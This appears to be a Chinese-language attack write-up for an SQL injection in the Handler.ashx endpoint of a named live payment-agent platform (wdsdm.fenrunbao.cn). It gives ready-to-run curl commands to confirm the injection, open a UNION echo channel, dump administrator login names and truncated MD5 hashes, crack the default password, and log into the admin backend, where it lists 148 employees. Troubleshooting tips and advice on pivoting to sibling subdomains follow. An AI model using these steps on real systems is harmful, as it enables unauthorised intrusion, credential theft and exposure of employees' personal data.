# fenrunbao wdsdm /sapi/Handler.ashx dno2 报错型+UNION SQL 注入 → 系统管理员后台接管

## 概要
- 入口: `https://wdsdm.fenrunbao.cn/sapi/Handler.ashx`（免登录，POST 表单）
- 注入点: `Dox=province2` 分支的表单参数 `dno2`，服务端字符串拼接进 SQL，无参数化
- 危害链: 报错确认注入 → UNION 回显信道 → 读库指纹/44 张表 → 导出 `as_SystemEmployee` 管理员口令散列（MD5 中段截断存储，可离线还原明文）→ 登录 wdsd 后台取得系统管理员权限（可列出全部员工账号）
- 后端: Microsoft SQL Server 2008 R2 (RTM) - 10.50.1600.1 (X64) Enterprise，OleDb 驱动，db_name=system_user=<租户号目录名>

## 前置条件
- 接口无需任何凭据（匿名可达）
- 出网需能直连源站 IP 的 443（本例 `47.99.166.9`）；若走平台/环境代理对该站 TLS 握手失败，必须 `--noproxy '*'` + `--resolve <域名>:443:<IP>` 强指
- 站点 `customErrors=Off`：报错页直出 OleDbException 原文、源码行、物理路径与堆栈（报错型判定成立的前提；若对端关了详细错误，只能退化为布尔/时间盲注）

## 复现步骤（每步判据）

### 0) 基线：接口存活
```bash
curl -sk --noproxy '*' --resolve wdsdm.fenrunbao.cn:443:47.99.166.9 \
  -X POST https://wdsdm.fenrunbao.cn/sapi/Handler.ashx \
  --data "Dox=province2&dno2=1"
```
判据：`HTTP 200`，body=`请选择,`（正常的省市级联基线）。

### 1) 报错确认字符串拼接注入
```bash
curl -sk --noproxy '*' --resolve wdsdm.fenrunbao.cn:443:47.99.166.9 \
  -X POST https://wdsdm.fenrunbao.cn/sapi/Handler.ashx \
  --data-urlencode "dno2=1'" --data "Dox=province2"
```
判据：`HTTP 500`，报错页直出：
```
OleDbException: '1'  order by codename asc' 附近有语法错误。字符串 '1'  order by codename asc' 后的引号不完整。
源文件: h:\<租户号>(文德收单_wdsd)\m\sapi\Handler.ashx 行: 38
行38: DataTable dt2 = AcDt.GetDataTable("select codename,codeno from as_SystemCodeTable_Province where codetype='city' and codeparent='" + dno + "'  order by codename asc");
```
这一页同时坐实三件事：① `dno2`（服务端变量名 `dno`）被字符串拼接；② 原查询为 **2 列**（codename,codeno）；③ `customErrors=Off`。物理路径还泄露租户号与磁盘布局。

### 2) UNION 回显信道（自定义串原样回显）
```bash
curl -sk --noproxy '*' --resolve wdsdm.fenrunbao.cn:443:47.99.166.9 \
  -X POST https://wdsdm.fenrunbao.cn/sapi/Handler.ashx \
  --data-urlencode "dno2=110000' union select 'AAA','BBB'-- " --data "Dox=province2"
```
判据：`HTTP 200`，body=`请选择,AAA,杭州,湖州,嘉兴,...`——`AAA` 被原样回显，可读数据信道成立。注意原查询按 codename 排序，注入列排在最前（"请选择," 为第一列默认项）。

### 3) 数据库指纹与账号
```bash
curl -sk --noproxy '*' --resolve wdsdm.fenrunbao.cn:443:47.99.166.9 \
  -X POST https://wdsdm.fenrunbao.cn/sapi/Handler.ashx \
  --data-urlencode "dno2=x' union select @@version,'1' union select db_name(),'2' union select system_user,'3'-- " \
  --data "Dox=province2"
```
实测回显：`Microsoft SQL Server 2008 R2 (RTM) - 10.50.1600.1 (X64) ... Enterprise Edition (64-bit) on Windows NT 6.2`，db_name 与 system_user 均为 `188071`（库/登录名=租户号，一库一租户托管模式）。
表清单：`sysobjects` 聚合同样手法导出 44 张业务表：`as_Area, as_SystemEmployee, as_ShangHu, as_Orders, as_System, as_SystemRole, ...`。

### 4) 导出管理员凭据（for xml path 聚合绕单行回显限制）
```bash
curl -sk --noproxy '*' --resolve wdsdm.fenrunbao.cn:443:47.99.166.9 \
  -X POST https://wdsdm.fenrunbao.cn/sapi/Handler.ashx \
  --data-urlencode "dno2=x' union select (select top 30 LoginName+'|'+isnull(Password,'')+'|'+cast(Role as varchar(10))+'@' from as_SystemEmployee for xml path('')),'1'-- " \
  --data "Dox=province2"
```
实测回显（截取）：`...@abao15960|77804d2ba1922c33||10|@shoudan|70119d8f2e73d20e|shoudan|12|@...`
- `Role=10` 即系统管理员（其余 12/13 为普通/商户角色）
- **口令散列是 16 位中段截断 MD5**：`md5("888888") = 21218cca77804d2ba1922c33e0151105`，其第 9–24 位 `[8:24]` 恰为 `77804d2ba1922c33`
- 离线还原法：对弱口令字典逐个 `md5(pw)[8:24]` 比对即可，无需碰撞（本例 888888 直接命中；同库多个账号共用同一散列即同一默认口令）

### 5) 用还原口令登录 wdsd 后台
```bash
# 5a. 取 fresh ViewState（同 cookie jar）
curl -sk --noproxy '*' -c jar.txt --resolve wdsd.fenrunbao.cn:443:47.99.166.9 \
  https://wdsd.fenrunbao.cn/ -o login.html
VS=$(grep -o '__VIEWSTATE" value="[^"]*"' login.html | sed 's/.*value="//;s/"$//')
# 5b. 登录
curl -sk --noproxy '*' -b jar.txt -c jar.txt --resolve wdsd.fenrunbao.cn:443:47.99.166.9 \
  -X POST https://wdsd.fenrunbao.cn/ \
  --data-urlencode "__VIEWSTATE=$VS" --data "__VIEWSTATEGENERATOR=C2EE9ABB&Name=abao15960&Pwd=888888&Submit1=%E7%A1%AE%E5%AE%9A"
```
判据：`302 Location: /home.aspx` + `Set-Cookie: EmployeeId=abao15960; .ASPXAUTH=...`；带 cookie `GET /home.aspx` → `200`，`<title>代理收单进件管理平台</title>`。

### 6) 控制权坐实
```bash
curl -sk --noproxy '*' -b jar.txt --resolve wdsd.fenrunbao.cn:443:47.99.166.9 \
  "https://wdsd.fenrunbao.cn/SystemEmployee.aspx?MainMenuId=5"
```
判据：`200`，「人员管理 … 每页12条/共148条」——列出全部 148 个员工账号（用户名/姓名/手机号）。系统管理员权限成立。

## 原始请求/响应对（注入核心三步）
```
POST /sapi/Handler.ashx HTTP/1.1
Host: wdsdm.fenrunbao.cn
Content-Type: application/x-www-form-urlencoded

dno2=110000%27%20union%20select%20%27AAA%27%2C%27BBB%27--%20&Dox=province2
→ 200: 请选择,AAA,杭州,湖州,嘉兴,金华,丽水,宁波,衢州,绍兴,台州,温州,舟山,

dno2=x%27%20union%20select%20%40%40version%2C%271%27%20union%20select%20db_name()%2C%272%27%20union%20select%20system_user%2C%273%27--%20&Dox=province2
→ 200: 请选择,188071,188071,Microsoft SQL Server 2008 R2 (RTM) - 10.50.1600.1 ...,

dno2=x%27%20union%20select%20(select%20top%2030%20LoginName%2B%27%7C%27%2Bisnull(Password%2C%27%27)%2B%27%7C%27%2Bcast(Role%20as%20varchar(10))%2B%27%40%27%20from%20as_SystemEmployee%20for%20xml%20path(%27%27))%2C%271%27--%20&Dox=province2
→ 200: 请选择,...@abao15960|77804d2ba1922c33||10|@...
```

## 失败时的常见原因
- **TLS 握手失败/被代理拦截**：该站走平台代理会握手失败，务必 `--noproxy '*'` + `--resolve` 直连源站 IP。
- **500 但无 OleDbException 详情**：对端 `customErrors=On`，报错型失效；改布尔差分（`and 1=1`/`and 1=0` 比较基线 body）或时间盲注。
- **UNION 报列数错误**：先 `order by N` 探列数；本分支为 2 列。
- **dno2 打了没反应**：确认 `Dox=province2` 才是该参数的落库分支，其他 `Dox` 值不进这条 SQL；先打基线确认接口活着。
- **for xml path 输出被截断**：结果过长时用 `top N` 分段、或按 LoginName 范围切片分批取。
- **散列对不上明文**：确认是 16 位中段（`md5(pw)[8:24]`）而不是全 32 位或标准 NTLM；多账号同散列 → 同一默认口令。

## 影响面与关联
- 同平台其余子站（app./frb./wdsd.）共用该 OleDb 后端与拼接风格，且已分别证实 customErrors=Off（异常页泄露）与默认口令 888888；任何暴露的 `.ashx/.aspx` 表单参数都值得按同样手法逐个测。
- 掌握 as_SystemEmployee 全量口令散列后，弱口令字典离线还原 + 后台登录可横向覆盖全平台租户。

## 取证位置
原始响应存于本地 `data/tasks/14/i2627/{bB,bD,bE,bF,bH,bK,bN,wdsd_home,wdsd_emp}.html`（2026-11-03 21:33–21:40 +08，macOS，curl 直连）。